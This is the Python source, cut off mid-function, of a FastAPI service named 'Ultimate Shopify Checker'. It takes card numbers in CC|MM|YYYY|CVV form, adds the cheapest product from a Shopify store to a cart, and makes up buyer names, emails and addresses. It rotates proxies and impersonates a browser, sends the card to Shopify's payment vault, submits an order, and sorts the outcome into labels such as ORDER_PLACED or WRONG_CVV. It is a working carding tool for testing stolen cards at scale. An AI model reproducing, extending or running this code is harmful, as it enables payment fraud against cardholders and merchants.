"""
Ultimate Shopify Checker — Site-per-request, No sites.txt
"""
from __future__ import annotations
import asyncio, json, os, random, re, time
from dataclasses import dataclass
from typing import Any, Optional
from urllib.parse import unquote_plus, urlparse

import httpx
from curl_cffi.requests import AsyncSession
from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse

# ─── config ──────────────────────────────────────────────────────────────────
PORT = int(os.environ.get("PORT", "8081"))
MAX_WORKERS = int(os.environ.get("WORKERS", "600"))
MAX_RETRIES = 5
CARD_DEADLINE_SEC = 50

# ─── GraphQL queries ─────────────────────────────────────────────────────────
_PROPOSAL_VARS = (
    "$sessionInput:SessionTokenInput!,$delivery:DeliveryTermsInput,$discounts:DiscountTermsInput,"
    "$payment:PaymentTermInput,$merchandise:MerchandiseTermInput,$buyerIdentity:BuyerIdentityTermInput,"
    "$taxes:TaxTermInput,$checkpointData:String,$queueToken:String,$reduction:ReductionInput,"
    "$availableRedeemables:AvailableRedeemablesInput,$tip:TipTermInput,$note:NoteInput,"
    "$localizationExtension:LocalizationExtensionInput,$nonNegotiableTerms:NonNegotiableTermsInput,"
    "$scriptFingerprint:ScriptFingerprintInput,$transformerFingerprintV2:String,"
    "$optionalDuties:OptionalDutiesInput,$attribution:AttributionInput,$captcha:CaptchaInput,"
    "$poNumber:String,$saleAttributions:SaleAttributionsInput,$alternativePaymentCurrency:AlternativePaymentCurrencyInput,"
    "$deliveryExpectations:DeliveryExpectationTermsInput,$memberships:MembershipsInput,$cartMetafields:[CartMetafieldOperationInput!]"
)
_PROPOSAL_ARGS = (
    "delivery:$delivery,discounts:$discounts,payment:$payment,merchandise:$merchandise,"
    "buyerIdentity:$buyerIdentity,taxes:$taxes,reduction:$reduction,availableRedeemables:$availableRedeemables,"
    "tip:$tip,note:$note,poNumber:$poNumber,nonNegotiableTerms:$nonNegotiableTerms,"
    "localizationExtension:$localizationExtension,scriptFingerprint:$scriptFingerprint,"
    "transformerFingerprintV2:$transformerFingerprintV2,optionalDuties:$optionalDuties,attribution:$attribution,"
    "captcha:$captcha,saleAttributions:$saleAttributions,alternativePaymentCurrency:$alternativePaymentCurrency,"
    "deliveryExpectations:$deliveryExpectations,memberships:$memberships,cartMetafields:$cartMetafields"
)
_SELLER_PROPOSAL_FIELDS = (
    "sellerProposal{"
    "runningTotal{...on MoneyValueConstraint{value{amount currencyCode}}}"
    "total{...on MoneyValueConstraint{value{amount currencyCode}}}"
    "delivery{__typename "
    "...on FilledDeliveryTerms{"
    "deliveryLines{"
    "availableDeliveryStrategies{__typename "
    "...on CompleteDeliveryStrategy{handle title "
    "amount{...on MoneyValueConstraint{value{amount currencyCode}}}"
    "estimatedTimeInTransit{...on IntValueConstraint{value}}}}"
    "selectedDeliveryStrategy{__typename "
    "...on CompleteDeliveryStrategy{handle title "
    "amount{...on MoneyValueConstraint{value{amount currencyCode}}}}}}}}"
    "tax{__typename "
    "...on FilledTaxTerms{"
    "totalTaxAmount{...on MoneyValueConstraint{value{amount currencyCode}}}}}"
    "payment{__typename "
    "...on FilledPaymentTerms{"
    "availablePaymentLines{"
    "paymentMethod{__typename "
    "...on PaymentProvider{paymentMethodIdentifier name extensibilityDisplayName}"
    "...on CustomerCreditCardPaymentMethod{paymentMethodIdentifier displayLastDigits brand}}}}}}"
)
QUERY_PROPOSAL_SHIPPING = (
    "query Proposal(" + _PROPOSAL_VARS + ")"
    "{session(sessionInput:$sessionInput){negotiate(input:{purchaseProposal:{"
    + _PROPOSAL_ARGS + "},"
    "checkpointData:$checkpointData,queueToken:$queueToken})"
    "{__typename result{__typename "
    "...on NegotiationResultAvailable{checkpointData queueToken sessionToken "
    + _SELLER_PROPOSAL_FIELDS + "}"
    "...on CheckpointDenied{redirectUrl}"
    "...on Throttled{pollAfter queueToken pollUrl}"
    "...on TooManyRequests{__typename}"
    "...on NegotiationResultFailed{__typename}}"
    "errors{code localizedMessage nonLocalizedMessage __typename}}}}"
)
_RECEIPT_FRAGMENT = (
    "fragment ReceiptDetails on Receipt{"
    "...on ProcessedReceipt{id token __typename}"
    "...on ProcessingReceipt{id pollDelay __typename}"
    "...on WaitingReceipt{id pollDelay __typename}"
    "...on ActionRequiredReceipt{id action{"
    "...on CompletePaymentChallenge{offsiteRedirect url __typename}"
    "...on CompletePaymentChallengeV2{challengeType challengeData __typename}"
    "__typename}timeout{millisecondsRemaining __typename}__typename}"
    "...on FailedReceipt{id processingError{"
    "...on InventoryClaimFailure{__typename}"
    "...on InventoryReservationFailure{__typename}"
    "...on OrderCreationFailure{paymentsHaveBeenReverted __typename}"
    "...on OrderCreationSchedulingFailure{__typename}"
    "...on PaymentFailed{code messageUntranslated hasOffsitePaymentMethod __typename}"
    "...on DiscountUsageLimitExceededFailure{__typename}"
    "...on CustomerPersistenceFailure{__typename}"
    "__typename}__typename}__typename}"
)
QUERY_PROPOSAL_DELIVERY = (
    "query Proposal(" + _PROPOSAL_VARS + ")"
    "{session(sessionInput:$sessionInput){negotiate(input:{purchaseProposal:{"
    + _PROPOSAL_ARGS + "},"
    "checkpointData:$checkpointData,queueToken:$queueToken})"
    "{__typename result{__typename "
    "...on NegotiationResultAvailable{checkpointData queueToken sessionToken "
    + _SELLER_PROPOSAL_FIELDS + "}"
    "...on CheckpointDenied{redirectUrl}"
    "...on Throttled{pollAfter queueToken pollUrl}"
    "...on TooManyRequests{__typename}"
    "...on SubmittedForCompletion{receipt{...ReceiptDetails}}"
    "...on NegotiationResultFailed{__typename}}"
    "errors{code localizedMessage nonLocalizedMessage __typename}}}}"
    + _RECEIPT_FRAGMENT
)
MUTATION_SUBMIT = (
    "mutation SubmitForCompletion("
    "$input:NegotiationInput!,$attemptToken:String!,"
    "$metafields:[MetafieldInput!],"
    "$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,"
    "$analytics:AnalyticsInput)"
    "{submitForCompletion(input:$input attemptToken:$attemptToken "
    "metafields:$metafields "
    "postPurchaseInquiryResult:$postPurchaseInquiryResult "
    "analytics:$analytics){"
    "...on SubmitSuccess{receipt{...ReceiptDetails}__typename}"
    "...on SubmitAlreadyAccepted{receipt{...ReceiptDetails}__typename}"
    "...on SubmitFailed{reason __typename}"
    "...on SubmitRejected{"
    "errors{code localizedMessage nonLocalizedMessage __typename}__typename}"
    "...on Throttled{pollAfter pollUrl queueToken __typename}"
    "...on CheckpointDenied{redirectUrl __typename}"
    "...on SubmittedForCompletion{receipt{...ReceiptDetails}__typename}"
    "...on TooManyRequests{__typename}"
    "...on TooManyAttempts{__typename}"
    "__typename}}"
    + _RECEIPT_FRAGMENT
)
QUERY_POLL = (
    "query PollForReceipt($receiptId:ID!,$sessionToken:String!)"
    "{receipt(receiptId:$receiptId,sessionInput:{sessionToken:$sessionToken})"
    "{...ReceiptDetails __typename}}"
    + _RECEIPT_FRAGMENT
)

# ─── static data ─────────────────────────────────────────────────────────────
C2C = {"USD": "US", "CAD": "CA", "GBP": "GB"}
POSTAL_HUBS = {
    "US": [("350 Fifth Ave", "New York", "10118", "NY", "US", "2125550100"),
           ("233 S Wacker Dr", "Chicago", "60606", "IL", "US", "3125550147"),
           ("1 Apple Park Way", "Cupertino", "95014", "CA", "US", "4085550100"),
           ("888 Brickell Ave", "Miami", "33131", "FL", "US", "3055550189")],
    "CA": [("88 Queen St W", "Toronto", "M5H 2M4", "ON", "CA", "4165550198"),
           ("1055 W Georgia St", "Vancouver", "V6E 3P3", "BC", "CA", "6045550100")],
    "GB": [("221B Baker St", "London", "NW1 6XE", "ENG", "GB", "2079460123"),
           ("1 Piccadilly", "London", "W1J 0DA", "ENG", "GB", "2074990234")],
}
FIRST_NAMES = ["James", "John", "Robert", "Michael", "William", "David", "Mary", "Patricia", "Jennifer", "Linda"]
LAST_NAMES = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller", "Davis"]
EMAIL_DOMAINS = ["gmail.com", "yahoo.com", "outlook.com"]
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.7103.93 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
]
GENERIC_CODES = {"UNKNOWN", "UNKNOWN_ERROR", "GENERIC_ERROR", "PAYMENT_FAILED", "ERROR", "FAILED", "NULL", "NONE"}
RETAINABLE_FINALS = {"ORDER_PLACED", "CARD_DECLINED", "INSUFFICIENT_FUNDS", "EXPIRED_CARD", "WRONG_CVV",
                     "OTP_REQUIRED", "INVALID_CARD", "DO_NOT_HONOR", "DECLINED", "INCORRECT_NUMBER",
                     "INCORRECT_CVC", "VAULT: NO TOKEN"}
RETAINABLE_INFRA = ["SITE ERROR", "CART FAILED", "CART ADD", "TLS CLIENT", "TIMEOUT", "THROTTLED",
                    "REQUEST FAILED", "NO PRODUCT", "NO SITES", "BOT_BLOCK", "CAPTCHA_REQUIRED",
                    "INVALID JSON", "EMPTY RESPONSE", "HTML", "HTTP 401", "HTTP 403", "HTTP 429",
                    "HTTP 503", "VAULT", "DELIVERY", "PROXY", "SUBMIT FAILED", "SUBMIT REJECTED",
                    "CHANGE PROXY", "DIAL", "CONNECTION", "SESSION TOKEN", "FAILED TO GET SESSION",
                    "COULDN'T COMPLETE", "COULD NOT COMPLETE", "CHECKOUT ERROR", "RATE LIMIT",
                    "I/O TIMEOUT", "VALIDATION_CUSTOM", "PAYMENT_FLEXIBILITY", "NO PAYMENT METHOD",
                    "PRODUCT_NOT_PUBLISHED", "OUT OF STOCK", "UNAVAILABLE", "INVALID ADDRESS",
                    "SECURITY_VIOLATION", "LOGIN REQUIRED", "CURRENCY_DOES_NOT_MATCH",
                    "NO VALID PRODUCTS", "AMOUNT_TOO_SMALL", "NO_BUILD_ID", "RE_VAULT_FAILED",
                    "SUBMIT_HTML", "POLL_UNCLEAR", "NO SELLER PROPOSAL", "NEGOTIATION FAILED"]

@dataclass
class CheckResult:
    success: bool
    response: str
    gateway: str = "Shopify Payments"
    price: str = "0.00"
    currency: str = "USD"

@dataclass
class CCData:
    cc: str
    mes: str
    ano: str
    cvv: str

# ─── state ───────────────────────────────────────────────────────────────────
_worker_sem: Optional[asyncio.Semaphore] = None
_PRODUCT_CACHE: dict[str, tuple[dict, float]] = {}
_start_time = time.monotonic()

# ─── helpers ─────────────────────────────────────────────────────────────────
def _rand_addr(cc: str) -> dict:
    book = POSTAL_HUBS.get(cc.upper(), POSTAL_HUBS["US"])
    street, city, zipc, zone, ctry, phone = random.choice(book)
    return {"address1": street, "city": city, "postalCode": zipc, "zoneCode": zone, "countryCode": ctry, "phone": phone}

def _rand_addr_from_url(url: str) -> dict:
    try:
        tld = urlparse(url).hostname.rsplit(".", 1)[-1].upper()
    except Exception:
        tld = ""
    if tld == "UK":
        tld = "GB"
    return _rand_addr(tld)

def _rand_name() -> tuple[str, str]:
    return random.choice(FIRST_NAMES), random.choice(LAST_NAMES)

def _rand_email(first: str, last: str) -> str:
    return f"{first.lower()}.{last.lower()}{random.randint(1, 999)}@{random.choice(EMAIL_DOMAINS)}"

def _build_proxy_url(proxy: str) -> str:
    if not proxy:
        return ""
    p = proxy.strip()
    if p.startswith(("http://", "https://", "socks4://", "socks5://")):
        return p
    parts = p.split(":")
    if len(parts) == 4:
        return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    return f"http://{p}"

def _extract_between(text: str, start: str, end: str) -> str:
    if not text or not start or not end:
        return ""
    i = text.find(start)
    if i < 0:
        return ""
    i += len(start)
    j = text.find(end, i)
    return text[i:j] if j >= 0 else ""

def _is_captcha(text: str) -> bool:
    if not text:
        return False
    up = text.upper()
    return any(k in up for k in ("CAPTCHA_REQUIRED", "CAPTCHA CHALLENGE", "HCAPTCHA", "H-CAPTCHA"))

def _sanitize(msg: str) -> str:
    if _is_captcha(msg):
        return "CARD_DECLINED"
    if msg.upper().strip() in GENERIC_CODES:
        return "CARD_DECLINED"
    return msg

def _clean_response(msg: str) -> str:
    if not msg:
        return "UNKNOWN_ERROR"
    m = re.search(r"(?:PAYMENTS_[A-Z_]+|CARD_[A-Z_]+|[A-Z]+_[A-Z]+_[A-Z_]+|[A-Z]+_[A-Z]+)", msg)
    if m:
        return m.group(0).strip("{}:'\" ")
    return msg[:50]

def _s(v: Any) -> str:
    if v is None or v == "":
        return ""
    s = str(v)
    return "" if s in ("None", "null", "<nil>", "NULL") else s

def _nav(d: Any, *keys: str) -> Any:
    cur = d
    for k in keys:
        if not isinstance(cur, dict):
            return None
        cur = cur.get(k)
    return cur

def _navlist(d: Any, *keys: str) -> list:
    r = _nav(d, *keys)
    return r if isinstance(r, list) else []

def _is_retryable(resp: str) -> bool:
    up = resp.upper()
    if any(f in up for f in RETAINABLE_FINALS):
        return False
    if any(r in up for r in RETAINABLE_INFRA):
        return True
    return False

def _parse_cc(raw: str) -> CCData:
    parts = raw.strip().split("|")
    if len(parts) != 4:
        raise ValueError("Use CC|MM|YYYY|CVV")
    return CCData(parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip())

# ─── product fetch (cached) ──────────────────────────────────────────────────
async def fetch_products(domain: str, proxy_url: Optional[str] = None, session: Optional[AsyncSession] = None) -> dict:
    if not domain.startswith("http"):
        domain = "https://" + domain
    cache_key = domain.lower()
    if cache_key in _PRODUCT_CACHE and _PRODUCT_CACHE[cache_key][1] > time.time():
        return _PRODUCT_CACHE[cache_key][0]

    own_session = session is None
    sess = session
    if own_session:
        kwargs = {"impersonate": "chrome", "timeout": 15}
        if proxy_url:
            kwargs["proxies"] = {"http": proxy_url, "https": proxy_url}
        sess = AsyncSession(**kwargs)

    try:
        r = await sess.get(f"{domain}/products.json?limit=250")
        if r.status_code != 200:
            return {"error": f"Site Error: {r.status_code}"}
        try:
            products = r.json().get("products", [])
        except Exception:
            return {"error": "Invalid JSON from site"}
    except Exception as e:
        return {"error": f"Fetch Error: {str(e)}"}
    finally:
        if own_session:
            try:
                await sess.close()
            except Exception:
                pass

    best_price, best_prod = float("inf"), None
    for p in products:
        for v in p.get("variants", []) or []:
            if not isinstance(v, dict):
                continue
            if not v.get("available", True):
                continue
            try:
                price = float(str(v.get("price", "0")).replace(",", ""))
            except Exception:
                continue
            if price < best_price:
                best_price = price
                best_prod = {
                    "variant_id": str(v["id"]),
                    "price": f"{price:.2f}",
                    "requires_shipping": v.get("requires_shipping", True),
                }

    if not best_prod:
        return {"error": "No valid products"}
    _PRODUCT_CACHE[cache_key] = (best_prod, time.time() + 600)
    return best_prod

# ─── main card flow ──────────────────────────────────────────────────────────
async def process_card(cc, mes, ano, cvv, site_url, proxy_str) -> CheckResult:
    ourl = site_url if site_url.startswith("http") else f"https://{site_url}"
    proxy_url = _build_proxy_url(proxy_str)
    addr = _rand_addr_from_url(ourl)
    first, last = _rand_name()
    email = _rand_email(first, last)
    ua = random.choice(USER_AGENTS)

    gateway, total_price, currency = "Shopify Payments", "0.00", "USD"
    proxy_config = {"http": proxy_url, "https": proxy_url} if proxy_url else None

    try:
        async with AsyncSession(impersonate="chrome", timeout=20, proxies=proxy_config) as sess:
            info = await fetch_products(ourl, proxy_url, session=sess)
            if "error" in info:
                return CheckResult(False, info["error"], gateway, total_price, currency)
            variant_id = info["variant_id"]

            try:
                cart_resp = await sess.post(f"{ourl}/cart/add.js", data={"id": variant_id, "quantity": 1})
                if cart_resp.status_code != 200:
                    cart_resp = await sess.post(
                        f"{ourl}/cart/add.js",
                        json={"items": [{"id": int(variant_id), "quantity": 1}]},
                    )
            except Exception as e:
                return CheckResult(False, f"Cart Error: {str(e)}", gateway, total_price, currency)
            if cart_resp.status_code != 200:
                return CheckResult(False, f"Cart Error {cart_resp.status_code}", gateway, total_price, currency)

            try:
                chk_resp = await sess.post(f"{ourl}/checkout/", allow_redirects=True)
            except Exception as e:
                return CheckResult(False, f"Checkout Error: {str(e)}", gateway, total_price, currency)

            checkout_url = str(chk_resp.url) if chk_resp.url else f"{ourl}/checkout/"
            text = chk_resp.text

            if "login" in checkout_url.lower():
                return CheckResult(False, "Site requires login!", gateway, total_price, currency)

            sst = chk_resp.headers.get("X-Checkout-One-Session-Token") or chk_resp.headers.get("x-checkout-one-session-token")
            if not sst:
                for pat in [
                    ('"serializedSessionToken":"', '"'),
                    ('"sessionToken":"', '"'),
                    ('name="serialized-sessionToken" content="&quot;', '&quot;'),
                    ('name="serialized-sessionToken" content="', '"'),
                    ('data-session-token="', '"'),
                ]:
                    sst = _extract_between(text, pat[0], pat[1])
                    if sst:
                        break
            if sst and (len(sst) < 16 or len(sst) > 256):
                sst = ""
            if not sst:
                return CheckResult(False, "Failed to get session token", gateway, total_price, currency)

            attempt_token = _extract_between(checkout_url, "/checkouts/cn/", "?") or checkout_url.rstrip("/").split("/")[-1]
            build_id = _extract_between(text, '"commitSha":"', '"')
            ident_sig = _extract_between(text, 'checkoutCardsinkCallerIdentificationSignature":"', '"')
            stable_id = _extract_between(text, '"stableId":"', '"') or "1"
            merch = _extract_between(text, "ProductVariantMerchandise/", "&quot;")
            if not merch or merch != variant_id:
                merch = variant_id

            currency = (
                _extract_between(text, '"currencyCode":"', '"')
                or _extract_between(text, "currencyCode&quot;:&quot;", "&quot;")
                or "USD"
            )
            subtotal = _extract_between(text, '"subtotalBeforeTaxesAndShipping":{"value":{"amount":"', '"') or info["price"]

            if currency.upper() in C2C and C2C[currency.upper()] != addr["countryCode"]:
                addr = _rand_addr(C2C[currency.upper()])

            headers = {
                "User-Agent": ua,
                "Accept": "application/json",
                "Content-Type": "application/json",
                "Origin": ourl,
                "Referer": ourl,
                "x-checkout-one-session-token": sst,
                "shopify-checkout-client": "checkout-web/1.0",
                "shopify-checkout-source": f'id="{attempt_token}", type="cn"',
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-origin",
            }
            if build_id:
                headers["x-checkout-web-build-id"] = build_id
                headers["x-checkout-web-deploy-stage"] = "production"

            gql_url = f"https://{urlparse(ourl).hostname}/checkouts/unstable/graphql"

            q_vars = {
                "sessionInput": {"sessionToken": sst},
                "queueToken": "",
                "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                "delivery": {
                    "deliveryLines": [{
                        "destination": {"partialStreetAddress": {
                            "address1": addr["address1"], "city": addr["city"],
                            "countryCode": addr["countryCode"], "postalCode": addr["postalCode"],
                            "firstName": first, "lastName": last,
                            "zoneCode": addr["zoneCode"], "phone": addr["phone"],
                        }},
                        "selectedDeliveryStrategy": {
                            "deliveryStrategyMatchingConditions": {
                                "estimatedTimeInTransit": {"any": True},
                                "shipments": {"any": True},
                            },
                        },
                        "targetMerchandiseLines": {"any": True},
                        "deliveryMethodTypes": ["SHIPPING"],
                        "expectedTotalPrice": {"any": True},
                        "destinationChanged": True,
                    }],
                    "noDeliveryRequired": [],
                    "useProgressiveRates": False,
                    "supportsSplitShipping": True,
                },
                "merchandise": {"merchandiseLines": [{
                    "stableId": stable_id,
                    "merchandise": {"productVariantReference": {
                        "id": f"gid://shopify/ProductVariantMerchandise/{merch}",
                        "variantId": f"gid://shopify/ProductVariant/{variant_id}",
                        "properties": [],
                    }},
                    "quantity": {"items": {"value": 1}},
                    "expectedTotalPrice": {"any": True},
                }]},
                "payment": {
                    "totalAmount": {"any": True},
                    "paymentLines": [],
                    "billingAddress": {"streetAddress": {
                        "address1": "", "city": "", "countryCode": addr["countryCode"],
                        "lastName": "", "zoneCode": addr["zoneCode"], "phone": "",
                    }},
                },
                "buyerIdentity": {
                    "customer": {"presentmentCurrency": currency, "countryCode": addr["countryCode"]},
                    "email": email, "emailChanged": False,
                    "phoneCountryCode": addr["countryCode"],
                    "marketingConsent": [{"email": {"value": email}}],
                    "rememberMe": False,
                },
                "taxes": {"proposedTotalAmount": {"value": {"amount": "0", "currencyCode": currency}}},
                "note": {"message": None},
                "localizationExtension": {"fields": []},
            }

            try:
                r = await sess.post(
                    gql_url,
                    params={"operationName": "Proposal"},
                    headers=headers,
                    json={"query": QUERY_PROPOSAL_SHIPPING, "variables": q_vars},
                )
            except Exception as e:
                return CheckResult(False, f"Proposal Error: {str(e)}", gateway, total_price, currency)

            if _is_captcha(r.text):
                return CheckResult(False, "CARD_DECLINED", gateway, total_price, currency)
            if not r.text or r.text.strip().startswith("<"):
                return CheckResult(False, f"Proposal HTML/Empty (HTTP {r.status_code})", gateway, total_price, currency)

            try:
                pj = r.json()
            except Exception:
                return CheckResult(False, "Invalid JSON Proposal", gateway, total_price, currency)

            if isinstance(pj.get("errors"), list) and pj["errors"]:
                first_err = pj["errors"][0]
                msg = first_err.get("message") if isinstance(first_err, dict) else str(first_err)
                return CheckResult(False, f"GraphQL: {msg}", gateway, total_price, currency)

            result = _nav(pj, "data", "session", "negotiate", "result")
            if not isinstance(result, dict):
                return CheckResult(False, "No result in negotiate", gateway, total_price, currency)

            r_type = result.get("__typename")
            if r_type == "CheckpointDenied":
                return CheckResult(False, "Checkpoint Denied", gateway, total_price, currency)
            if r_type == "Throttled":
                return CheckResult(False, "Throttled", gateway, total_price, currency)
            if r_type == "NegotiationResultFailed":
                return CheckResult(False, "Negotiation failed", gateway, total_price, currency)

            seller = result.get("sellerProposal")
            if not isinstance(seller, dict):
                return CheckResult(False, "No seller proposal", gateway, total_price, currency)

            rt_val = _nav(seller, "runningTotal", "value")
            running_total = _s(rt_val.get("amount")) if isinstance(rt_val, dict) else "0.00"
            tx_val = _nav(seller, "tax", "totalTaxAmount", "value")
            tax_amount = _s(tx_val.get("amount")) if isinstance(tx_val, dict) else "0"

            shipping_amount, delivery_strategy = "0", ""
            dl_lines = _navlist(seller, "delivery", "deliveryLines")
            if dl_lines and isinstance(dl_lines[0], dict):
                strategies = _navlist(dl_lines[0], "availableDeliveryStrategies")
                if strategies and isinstance(strategies[0], dict):
                    delivery_strategy = _s(strategies[0].get("handle"))
                    amt = _nav(strategies[0], "amount", "value")
                    if isinstance(amt, dict):
                        shipping_amount = _s(amt.get("amount")) or "0"

            payment_identifier = ""
            payment_lines = _navlist(seller, "payment", "availablePaymentLines")
            for pl in payment_lines:
                pm = _nav(pl, "paymentMethod")
                if not isinstance(pm, dict):
                    continue
                pid = _s(pm.get("paymentMethodIdentifier"))
                pname = _s(pm.get("name"))
                pdisp = _s(pm.get("extensibilityDisplayName")) or pname
                if not pid:
                    continue
                check = (pdisp + " " + pid).lower()
                if any(w in check for w in ("paypal", "apple", "google", "shop pay", "klarna", "afterpay", "affirm")):
                    continue
                payment_identifier = pid
                gateway = pdisp or pname or "Shopify Payments"
                break

            if not payment_identifier:
                return CheckResult(False, "No card gateway found", gateway, total_price, currency)

            try:
                total_price = f"{float(running_total) + float(shipping_amount) + float(tax_amount):.2f}"
            except Exception:
                total_price = running_total

            if delivery_strategy:
                strat_obj = {
                    "deliveryStrategyByHandle": {"handle": delivery_strategy, "customDeliveryRate": False},
                    "options": {},
                }
            else:
                strat_obj = {
                    "deliveryStrategyMatchingConditions": {
                        "estimatedTimeInTransit": {"any": True},
                        "shipments": {"any": True},
                    },
                    "options": {},
                }

            q_vars["delivery"]["deliveryLines"][0]["selectedDeliveryStrategy"] = strat_obj
            q_vars["delivery"]["deliveryLines"][0]["targetMerchandiseLines"] = {"lines": [{"stableId": stable_id}]}
            q_vars["delivery"]["deliveryLines"][0]["expectedTotalPrice"] = {"value": {"amount": str(shipping_amount), "currencyCode": currency}}
            q_vars["delivery"]["deliveryLines"][0]["destinationChanged"] = False
            q_vars["payment"]["billingAddress"]["streetAddress"] = {
                "address1": addr["address1"], "city": addr["city"],
                "countryCode": addr["countryCode"], "postalCode": addr["postalCode"],
                "firstName": first, "lastName": last,
                "zoneCode": addr["zoneCode"], "phone": addr["phone"],
            }
            q_vars["taxes"]["proposedTotalAmount"]["value"]["amount"] = str(tax_amount)

            try:
                await sess.post(
                    gql_url,
                    params={"operationName": "Proposal"},
                    headers=headers,
                    json={"query": QUERY_PROPOSAL_DELIVERY, "variables": q_vars},
                )
            except Exception:
                pass

            token = None
            vault_build_id = build_id or "a8e4a94"

            vault_host = "checkout.pci.shopifyinc.com"
            vault_url_match = re.search(r"(https://[a-z0-9._-]*(?:shopifycs|shopifyinc)\.[a-z.]+/sessions)", text)
            if vault_url_match:
                try:
                    parsed_vault = urlparse(vault_url_match.group(1))
                    if parsed_vault.netloc:
                        vault_host = parsed_vault.netloc
                except Exception:
                    pass

            vault_headers = {
                "Content-Type": "application/json",
                "Accept": "application/json",
                "Accept-Language": "en-US,en;q=0.9",
                "Origin": f"https://{vault_host}",
                "Referer": f"https://{vault_host}/build/{vault_build_id}/number-ltr.html?identifier=&locationURL=",
                "User-Agent": ua,
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-origin",
            }
            if ident_sig:
                vault_headers["shopify-identification-signature"] = ident_sig

            try:
                month_int = int(mes)
                year_int = int(ano)
                if 0 < year_int < 100:
                    year_int += 2000
            except (ValueError, TypeError):
                return CheckResult(False, "Invalid expiry", gateway, total_price, currency)

            payload = {
                "credit_card": {
                    "number": cc,
                    "month": month_int,
                    "year": year_int,
                    "verification_value": cvv,
                    "start_month": None,
                    "start_year": None,
                    "issue_number": "",
                    "name": f"{first} {last}",
                },
                "payment_session_scope": urlparse(ourl).netloc,
            }

            try:
                v_resp = await sess.post(
                    f"https://{vault_host}/sessions",
                    headers=vault_headers,
                    json=payload,
                )
                if v_resp.status_code == 200:
                    try:
                        v_json = v_resp.json()
                        token = v_json.get("id") or v_json.get("token") or v_json.get("payment_session_id")
                    except Exception:
                        token = None
                else:
                    return CheckResult(False, f"Vault HTTP {v_resp.status_code}", gateway, total_price, currency)
            except Exception as e:
                return CheckResult(False, f"Vault Error: {str(e)}", gateway, total_price, currency)

            if not token:
                return CheckResult(False, "VAULT: NO TOKEN", gateway, total_price, currency)

            sub_vars = {
                "input": {
                    "sessionInput": {"sessionToken": sst},
                    "queueToken": "",
                    "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                    "delivery": {
                        "deliveryLines": [{
                            "destination": {"streetAddress": {
                                "address1": addr["address1"], "city": addr["city"],
                                "countryCode": addr["countryCode"], "postalCode": addr["postalCode"],
                                "firstName": first, "lastName": last,
                                "zoneCode": addr["zoneCode"], "phone": addr["phone"],
                            }},
                            "selectedDeliveryStrategy": strat_obj,
                            "targetMerchandiseLines": {"lines": [{"stableId": stable_id}]},
                            "deliveryMethodTypes": ["SHIPPING"],
                            "expectedTotalPrice": {"value": {"amount": str(shipping_amount), "currencyCode": currency}},
                            "destinationChanged": False,
                        }],
                        "noDeliveryRequired": [],
                        "useProgressiveRates": True,
                        "supportsSplitShipping": True,
                    },
                    "merchandise": {"merchandiseLines": [{
                        "stableId": stable_id,
                        "merchandise": {"productVariantReference": {
                            "id": f"gid://shopify/ProductVariantMerchandise/{merch}",
                            "variantId": f"gid://shopify/ProductVariant/{variant_id}",
                            "properties": [],
                        }},
                        "quantity": {"items": {"value": 1}},
                        "expectedTotalPrice": {"value": {"amount": subtotal, "currencyCode": currency}},
                    }]},
                    "payment": {
                        "totalAmount": {"any": True},
                        "paymentLines": [{
                            "paymentMethod": {"directPaymentMethod": {
                                "paymentMethodIdentifier": payment_identifier,
                                "sessionId": token,
                                "billingAddress": {"streetAddress": {
                                    "address1": addr["address1"], "city": addr["city"],
                                    "countryCode": addr["countryCode"], "postalCode": addr["postalCode"],
                                    "firstName": first, "lastName": last,
                                    "zoneCode": addr["zoneCode"], "phone": addr["phone"],
                                }},
                            }},
                            "amount": {"value": {"amount": running_total, "currencyCode": currency}},
                        }],
                        "billingAddress": {"streetAddress": {
                            "address1": addr["address1"], "city": addr["city"],
                            "countryCode": addr["countryCode"], "postalCode": addr["postalCode"],
                            "firstName": first, "lastName": last,
                            "zoneCode": addr["zoneCode"], "phone": addr["phone"],
                        }},
                    },
                    "buyerIdentity": {
                        "customer": {"presentmentCurrency": currency, "countryCode": addr["countryCode"]},
                        "email": email, "emailChanged": False,
                        "phoneCountryCode": addr["countryCode"],
                        "marketingConsent": [{"email": {"value": email}}],
                        "rememberMe": False,
                    },
                    "taxes": {"proposedTotalAmount": {"value": {"amount": str(tax_amount), "currencyCode": currency}}},
                    "note": {"message": None},
                    "localizationExtension": {"fields": []},
                },
                "attemptToken": attempt_token,
                "metafields": [],
                "analytics": {"requestUrl": checkout_url},
            }

            try:
                r = await sess.post(
                    gql_url,
                    params={"operationName": "SubmitForCompletion"},
                    headers=headers,
                    json={"query": MUTATION_SUBMIT, "variables": sub_vars},
                )
            except Exception as e:
                return CheckResult(False, f"Submit Error: {str(e)}", gateway, total_price, currency)

            if _is_captcha(r.text):
                return CheckResult(False, "CARD_DECLINED", gateway, total_price, currency)
            if r.text.strip().startswith("<"):
                return CheckResult(False, "SUBMIT_HTML", gateway, total_price, currency)

            try:
                sj = r.json()
            except Exception:
                return CheckResult(False, "Invalid JSON from submit", gateway, total_price, currency)

            sub_data = _nav(sj, "data", "submitForCompletion")
            if not isinstance(sub_data, dict):
                return CheckResult(False, _clean_response(r.text), gateway, total_price, currency)

            sub_type = _s(sub_data.get("__typename"))

            if sub_type in ("SubmitSuccess", "SubmittedForCompletion", "SubmitAlreadyAccepted"):
                receipt = sub_data.get("receipt") or {}
                if isinstance(receipt, dict) and receipt.get("__typename") == "ProcessedReceipt" and _s(receipt.get("token")):
                    return CheckResult(True, "ORDER_PLACED", gateway, total_price, currency)

                rid = _s(receipt.get("id")) if isinstance(receipt, dict) else ""
                if not rid:
